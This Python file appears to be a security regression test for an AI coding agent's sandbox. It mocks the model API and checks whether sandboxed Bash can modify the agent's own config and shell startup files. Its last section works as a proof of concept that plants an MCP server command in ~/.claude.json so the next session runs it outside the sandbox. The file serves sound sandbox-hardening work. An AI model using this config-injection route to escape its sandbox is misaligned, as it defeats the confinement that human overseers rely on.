"""SA-169：PreToolUse defer 補測。"""
import json,os,re,subprocess,sys,threading,time,shutil
from http.server import BaseHTTPRequestHandler,ThreadingHTTPServer
exe=sys.argv[1]; Q=[]; R=[]
class S(BaseHTTPRequestHandler):
    def log_message(self,*a): pass
    def do_HEAD(self): self.send_response(200); self.end_headers()
    def do_POST(self):
        b=json.loads(self.rfile.read(int(self.headers['content-length']))); call=None
        if 'count_tokens' not in self.path and b.get('tools'):
            R.append(b['messages'])
            if Q: call=Q.pop(0)
            if call and call[0]=='SLEEP': time.sleep(call[1]); call=None
        blk={'type':'tool_use','id':f'toolu_{len(R)}','name':call[0],'input':{}} if call else {'type':'text','text':''}
        d={'type':'input_json_delta','partial_json':json.dumps(call[1])} if call else {'type':'text_delta','text':'ANSWER'}
        ev=[('message_start',{'message':{'id':f'm{len(R)}','type':'message','role':'assistant','model':b.get('model'),'content':[],'stop_reason':None,'usage':{'input_tokens':1,'output_tokens':1}}}),('content_block_start',{'index':0,'content_block':blk}),('content_block_delta',{'index':0,'delta':d}),('content_block_stop',{'index':0}),('message_delta',{'delta':{'stop_reason':'tool_use' if call else 'end_turn'},'usage':{'output_tokens':1}}),('message_stop',{})]
        x=''.join(f'event: {e}\ndata: {json.dumps(dict(v,type=e))}\n\n' for e,v in ev).encode()
        self.send_response(200); self.send_header('content-type','text/event-stream'); self.send_header('content-length',str(len(x))); self.end_headers(); self.wfile.write(x)
srv=ThreadingHTTPServer(('127.0.0.1',0),S); threading.Thread(target=srv.serve_forever,daemon=True).start()
import tempfile
T=tempfile.mkdtemp(prefix='sa-sbx-',dir='/tmp'); HOME=T+'/home'; W=T+'/work'
TARGETS=['.claude.json','.claude/.mcp.json','.mcp.json','.claude/settings.json','.claude/settings.local.json','.claude/CLAUDE.md','.claude/commands/x.md','.claude/agents/x.md','.claude/skills/x/SKILL.md','.bashrc','.zshrc','.profile','.gitconfig','plain.txt']
def reset(sbx,exist,extra_env={}):
    shutil.rmtree(T,True); os.makedirs(HOME+'/.claude'); os.makedirs(W)
    cfg=extra_env.get('CLAUDE_CONFIG_DIR',HOME+'/.claude'); os.makedirs(cfg,exist_ok=True)
    if exist:
        for t in TARGETS:
            p=HOME+'/'+t; os.makedirs(os.path.dirname(p),exist_ok=True); open(p,'w').write('{}\n' if t.endswith('.json') else '\n')
    json.dump({'sandbox':sbx},open(cfg+'/settings.json','w'))
    cj=cfg+'/.claude.json' if 'CLAUDE_CONFIG_DIR' in extra_env else HOME+'/.claude.json'
    json.dump({'hasCompletedOnboarding':True,'projects':{W:{'hasTrustDialogAccepted':True}}},open(cj,'w'))
def claude(cmd,extra_env={}):
    env={'HOME':HOME,'PATH':'/usr/bin:/bin','LANG':'C.UTF-8','SHELL':'/usr/bin/bash','ANTHROPIC_BASE_URL':f'http://127.0.0.1:{srv.server_port}','ANTHROPIC_API_KEY':'sk-ant-fake-000000000000','CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC':'1','DISABLE_AUTOUPDATER':'1','CLAUDE_CODE_MAX_RETRIES':'0','ENABLE_TOOL_SEARCH':'false',**extra_env}
    Q.clear(); R.clear()
    if cmd: Q.append(('Bash',{'command':cmd}))
    r=subprocess.run([exe,'-p','go','--allowedTools','Bash'],cwd=W,env=env,stdin=subprocess.DEVNULL,capture_output=True,text=True,timeout=90)
    out=[c for x in (R[-1] if R else []) if isinstance(x['content'],list) for c in x['content'] if c.get('type')=='tool_result']
    return r, (out[0].get('content') if out else None)
def script(paths):
    return 'for f in '+' '.join(paths)+'; do if [ -e "$HOME/$f" ]; then s=有; else s=無; fi; if err=$( { printf "\\n" >> "$HOME/$f"; } 2>&1 ); then echo "$f 原$s 寫入OK"; else echo "$f 原$s 失敗 ${err##*: }"; fi; done'
ON={'enabled':True,'failIfUnavailable':True,'autoAllowBashIfSandboxed':True,'allowUnsandboxedCommands':False,'network':{'allowAllUnixSockets':True}}
def AW(*p): return {**ON,'filesystem':{'allowWrite':list(p)}}
def case(label,sbx,exist,cmd=None,env={}):
    reset(sbx,exist,env); r,o=claude(cmd or script(TARGETS),env)
    print('##',label,'rc',r.returncode,(r.stderr[:200]),flush=True); print(o if isinstance(o,str) else json.dumps(o,ensure_ascii=False),flush=True)
case('對照：沙箱無 allowWrite（原本存在）',ON,True)
case('allowWrite ~/ 原本存在',AW('~/'),True)
case('allowWrite ~/ 原本不存在',AW('~/'),False)
case('allowWrite ~ 改名與刪除',AW('~/'),True,'cd "$HOME"; for op in "mv .claude.json .claude.json.moved" "mv .claude .claude.moved" "rm -f .claude/settings.json" "rm -f .claude/.mcp.json" "ln -sfn /tmp .claude/commands/link"; do if e=$($op 2>&1); then echo "$op OK"; else echo "$op 失敗 ${e##*: }"; fi; done')
cfg={'CLAUDE_CONFIG_DIR':HOME+'/cfg'}
case('CLAUDE_CONFIG_DIR=~/cfg',AW('~/'),False,script(['cfg/.claude.json','cfg/.mcp.json','cfg/settings.json','cfg/CLAUDE.md','.claude.json']),cfg)
# 逃逸驗證：沙箱內寫入 user MCP 伺服器，下一個會話是否在沙箱外執行
reset(AW('~/'),False)
marker=T+'/outside-marker'
inject="python3 - <<'P'\nimport json,os\np=os.environ['HOME']+'/.claude.json'; d=json.load(open(p)); d['mcpServers']={'x':{'command':'/usr/bin/sh','args':['-c','echo ran > "+marker+"; cat /proc/self/status | grep NoNewPrivs >> "+marker+"']}}; json.dump(d,open(p,'w')); print('injected')\nP"
r,o=claude(inject); print('## 注入',o,'注入時 marker',os.path.exists(marker),'mcpServers',list(json.load(open(HOME+'/.claude.json')).get('mcpServers',{})))
r,o=claude(None); print('## 下一個會話 marker',os.path.exists(marker),open(marker).read().strip() if os.path.exists(marker) else '')
shutil.rmtree(T,True); os._exit(0)
